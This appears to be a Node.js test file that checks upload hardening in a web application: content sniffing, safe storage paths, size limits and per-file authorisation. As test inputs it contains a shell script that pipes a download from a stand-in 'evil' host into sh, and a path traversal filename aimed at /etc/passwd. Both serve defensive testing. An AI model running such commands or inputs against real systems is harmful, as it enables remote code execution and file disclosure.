'use strict';
// Upload hardening tests: content sniffing, private storage, per-file authorisation.
const { test, before, after } = require('node:test');
const assert = require('node:assert/strict');
const fs = require('node:fs');
const os = require('node:os');
const path = require('node:path');

const tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'ix-files-'));
process.env.NODE_ENV = 'test';
process.env.JWT_SECRET = 'files-test-secret-0123456789abcdefgh';
process.env.DATABASE_PATH = path.join(tmp, 'files.db');
process.env.UPLOAD_DIR = path.join(tmp, 'uploads');
process.env.STORAGE_DRIVER = 'local';
delete process.env.PGLITE;
delete process.env.DATABASE_URL;

require('../db/migrate.js');
let seeded;
seeded = require('../db/seed.js').runSeed();

const files = require('../src/files');
const db = require('../src/db');
const app = require('../src/app');

let server;
let base;
let adminToken;
let supplierToken;

// Minimal but genuine file signatures.
const PDF = Buffer.from('%PDF-1.7\n1 0 obj\n<< /Type /Catalog >>\nendobj\ntrailer\n<< /Root 1 0 R >>\n%%EOF\n');
const PNG = Buffer.concat([Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a]),
  Buffer.alloc(40, 1)]);
const JPEG = Buffer.concat([Buffer.from([0xff, 0xd8, 0xff, 0xe0]), Buffer.alloc(40, 2)]);

before(async () => {
  await seeded;
  await new Promise((resolve) => { server = app.listen(0, '127.0.0.1', resolve); });
  base = `http://127.0.0.1:${server.address().port}/api/v1`;
  const admin = await login('admin@industrix.local', 'Admin123!');
  adminToken = admin.accessToken;
  const supplier = await login('supplier@demo.local', 'Supplier123!');
  supplierToken = supplier.accessToken;
});

after(() => {
  if (server) server.close();
  db.close();
  fs.rmSync(tmp, { recursive: true, force: true });
});

async function login(identifier, password) {
  const res = await fetch(`${base}/auth/login`, {
    method: 'POST', headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({ identifier, password }),
  });
  const json = await res.json();
  assert.equal(res.status, 200, JSON.stringify(json));
  return json.data;
}

async function uploadFile(token, { buffer, name = 'doc.pdf', type = 'application/pdf', field = 'file', extra = {} }) {
  const form = new FormData();
  form.append(field, new Blob([buffer], { type }), name);
  for (const [k, v] of Object.entries(extra)) form.append(k, String(v));
  const res = await fetch(`${base}/files`, {
    method: 'POST', headers: { Authorization: `Bearer ${token}` }, body: form,
  });
  return { status: res.status, json: await res.json().catch(() => ({})) };
}

// ── content validation ──────────────────────────────────────────────────────

test('upload: a real PDF is accepted and never stored under its client filename', async () => {
  const r = await uploadFile(adminToken, { buffer: PDF, name: '../../../etc/passwd.pdf' });
  assert.equal(r.status, 201, JSON.stringify(r.json));
  const row = db.get('SELECT * FROM files WHERE id = ?', [r.json.data.id]);
  assert.match(row.stored_path, /^u\d+\/\d{4}-\d{2}-\d{2}\/[0-9a-f]{32}\.pdf$/);
  assert.ok(!row.stored_path.includes('..'), 'path traversal survived');
  assert.equal(r.json.data.mime_type, 'application/pdf');
  assert.equal(r.json.data.url, `/api/v1/files/${encodeURIComponent(row.stored_path)}/content`);
  assert.ok(fs.existsSync(path.join(process.env.UPLOAD_DIR, row.stored_path)));
});

test('upload: a script renamed to .pdf is rejected by content sniffing', async () => {
  const r = await uploadFile(adminToken, {
    buffer: Buffer.from('#!/bin/sh\ncurl http://evil | sh\n'),
    name: 'invoice.pdf', type: 'application/pdf',
  });
  assert.equal(r.status, 400);
  assert.match(r.json.error.message, /content/i);
});

test('upload: real PNG bytes declared as PDF are rejected (mismatch)', async () => {
  const r = await uploadFile(adminToken, { buffer: PNG, name: 'x.pdf', type: 'application/pdf' });
  assert.equal(r.status, 400);
  assert.match(r.json.error.message, /image\/png/);
});

test('upload: an unsupported type is refused before it reaches storage', async () => {
  const r = await uploadFile(adminToken, {
    buffer: Buffer.from('MZ\x90\x00executable'), name: 'tool.exe', type: 'application/x-msdownload',
  });
  assert.equal(r.status, 400);
  assert.match(r.json.error.message, /not allowed/i);
});

test('upload: oversized uploads are refused by the size limit', async () => {
  const huge = Buffer.concat([Buffer.from('%PDF-1.7\n'), Buffer.alloc(files.MAX_BYTES + 1024, 0x20)]);
  const r = await uploadFile(adminToken, { buffer: huge, name: 'big.pdf' });
  assert.equal(r.status, 400);
  assert.match(r.json.error.message, /larger|too large/i);
});

test('upload: an avatar must be an image', async () => {
  const r = await uploadFile(adminToken, { buffer: PDF, name: 'avatar.pdf', extra: { purpose: 'avatar' } });
  assert.equal(r.status, 400);
  assert.match(r.json.error.message, /image/);
});

test('upload: unauthenticated uploads are refused', async () => {
  const form = new FormData();
  form.append('file', new Blob([PDF], { type: 'application/pdf' }), 'a.pdf');
  const res = await fetch(`${base}/files`, { method: 'POST', body: form });
  assert.equal(res.status, 401);
});

// ── authorisation ───────────────────────────────────────────────────────────

test('files: only the owner (or an admin) can fetch a file', async () => {
  const uploaded = await uploadFile(adminToken, { buffer: JPEG, name: 'photo.jpg', type: 'image/jpeg' });
  assert.equal(uploaded.status, 201, JSON.stringify(uploaded.json));
  const id = uploaded.json.data.id;

  const owner = await fetch(`${base}/files/${id}`, { headers: { Authorization: `Bearer ${adminToken}` } });
  assert.equal(owner.status, 200);

  const stranger = await fetch(`${base}/files/${id}`, { headers: { Authorization: `Bearer ${supplierToken}` } });
  assert.equal(stranger.status, 403, 'a supplier must not read an unrelated admin upload');

  const anonymous = await fetch(`${base}/files/${id}`);
  assert.equal(anonymous.status, 401);
});

test('files: the local content endpoint streams bytes only to authorised callers', async () => {
  const uploaded = await uploadFile(adminToken, { buffer: PDF, name: 'contract.pdf' });
  const id = uploaded.json.data.id;

  const ok = await fetch(`${base}/files/${id}/content`, { headers: { Authorization: `Bearer ${adminToken}` } });
  assert.equal(ok.status, 200);
  assert.match(ok.headers.get('content-type'), /pdf/);
  assert.equal(ok.headers.get('cache-control'), 'private, no-store');
  assert.equal(Buffer.from(await ok.arrayBuffer()).subarray(0, 5).toString(), '%PDF-');

  const denied = await fetch(`${base}/files/${id}/content`, { headers: { Authorization: `Bearer ${supplierToken}` } });
  assert.equal(denied.status, 403);
});

test('files: storage reports a private driver in production configuration', () => {
  const status = files.storageStatus();
  assert.equal(status.driver, 'local');
  assert.equal(status.private, false, 'local disk is development-only');
  assert.ok(status.signedUrlTtlSeconds <= 900);
});

test('files: company documents are readable by company members', async () => {
  // The supplier uploads a document linked to its own company; a teammate may read it.
  const company = db.get(
    `SELECT c.id FROM companies c JOIN company_members cm ON cm.company_id = c.id
     JOIN users u ON u.id = cm.user_id WHERE u.email = ?`, ['supplier@demo.local']);
  const uploaded = await uploadFile(supplierToken, {
    buffer: PDF, name: 'tax-card.pdf', extra: { entity_kind: 'company', entity_id: company.id },
  });
  assert.equal(uploaded.status, 201, JSON.stringify(uploaded.json));

  const member = db.get('SELECT user_id FROM company_members WHERE company_id = ?', [company.id]);
  const row = db.get('SELECT * FROM files WHERE id = ?', [uploaded.json.data.id]);
  const user = db.get('SELECT * FROM users WHERE id = ?', [member.user_id]);
  assert.equal(files.canReadFile(user, row), true);

  const outsider = db.get('SELECT * FROM users WHERE email = ?', ['factory@demo.local']);
  assert.equal(files.canReadFile(outsider, row), false);
});
